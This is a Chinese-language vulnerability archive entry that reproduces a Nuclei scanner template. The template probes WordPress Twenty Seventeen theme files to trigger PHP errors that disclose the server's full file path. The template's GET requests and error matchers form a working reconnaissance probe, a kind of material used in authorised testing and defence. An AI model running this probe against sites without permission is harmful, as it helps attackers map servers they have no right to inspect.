---
title: 'wp-twenty-theme-fpd: WordPress Twenty Seventeen - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Twenty Seventeen
published: '2025-12-02'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-twenty-theme-fpd.yaml
biupoc_url: https://poc.biu.life/ti/ybococHdxa4B6vrwFFg72RXaF8ll3mZ3h9f4Q7-dEFy4z15QHaocorFhual8jaw0iPNt4Gicxle-50mTAC5tmAxRyO8ftSU7wJ9LJZj0SDLoj_-gNZlgP7Y
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-twenty-seventeen-full-path-disclosure_28544
- https://s4e.io/tools/wordpress-twenty-seventeen-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-twenty-theme-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://cve.imfht.com/poc_detail/37b7db80a14ea617192c5919393f9de7ef4d24bc
- https://t3rry1ng.com/blog/nuclei-poc-2025-11-25
- https://wordpress.org/themes/twentyseventeen/
---

# wp-twenty-theme-fpd: WordPress Twenty Seventeen - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ybococHdxa4B6vrwFFg72RXaF8ll3mZ3h9f4Q7-dEFy4z15QHaocorFhual8jaw0iPNt4Gicxle-50mTAC5tmAxRyO8ftSU7wJ9LJZj0SDLoj_-gNZlgP7Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Twenty Seventeen
- **收录日期**：2025-12-02
- **PoC 状态**：Public

## 描述

WordPress Twenty Seventeen theme files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-twenty-theme-fpd

info:
  name: WordPress Twenty Seventeen - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Twenty Seventeen theme files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/themes/twentyseventeen/
  metadata:
    max-request: 1
    verified: true
    publicwww-query: "/wp-content/themes/twentyseventeen/"
  tags: debug,wordpress,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/twentyseventeen/inc/template-tags.php"
      - "{{BaseURL}}/wp-content/themes/twentyseventeen/inc/"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "/themes/twentyseventeen/")'
          - 'contains_all(body, "Fatal error", "Call to undefined function")'
        condition: and
# digest: 490a00463044022025f813d046a7d73d86c8e0f23968c9facf91c7443e09f16b8da0cb737aa9ec8a022000ed0a4a0cb26f5d4d4fe3e915736d0d65a99defac1e897484cf6f88303d34a3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-twenty-theme-fpd-wordpress-twenty-seventeen-full-path-disclosure.yaml`](../../pocs/2025/2025_wp-twenty-theme-fpd-wordpress-twenty-seventeen-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-twenty-theme-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-twenty-seventeen-full-path-disclosure_28544
- https://s4e.io/tools/wordpress-twenty-seventeen-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-twenty-theme-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://cve.imfht.com/poc_detail/37b7db80a14ea617192c5919393f9de7ef4d24bc
- https://t3rry1ng.com/blog/nuclei-poc-2025-11-25
- https://wordpress.org/themes/twentyseventeen/
